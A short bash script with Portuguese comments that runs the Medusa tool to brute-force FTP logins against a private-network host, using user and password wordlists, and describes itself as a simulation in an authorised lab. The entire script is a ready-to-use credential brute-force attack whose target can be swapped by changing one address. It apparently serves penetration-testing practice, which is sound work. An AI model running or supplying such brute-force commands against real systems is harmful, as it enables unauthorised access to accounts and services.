
#!/bin/bash

# Simulação de força bruta FTP em laboratório autorizado

echo "Iniciando teste FTP com Medusa..."

medusa -h 192.168.56.101 \
-U wordlists/users.txt \
-P wordlists/pass.txt \
-M ftp

echo "Teste finalizado."
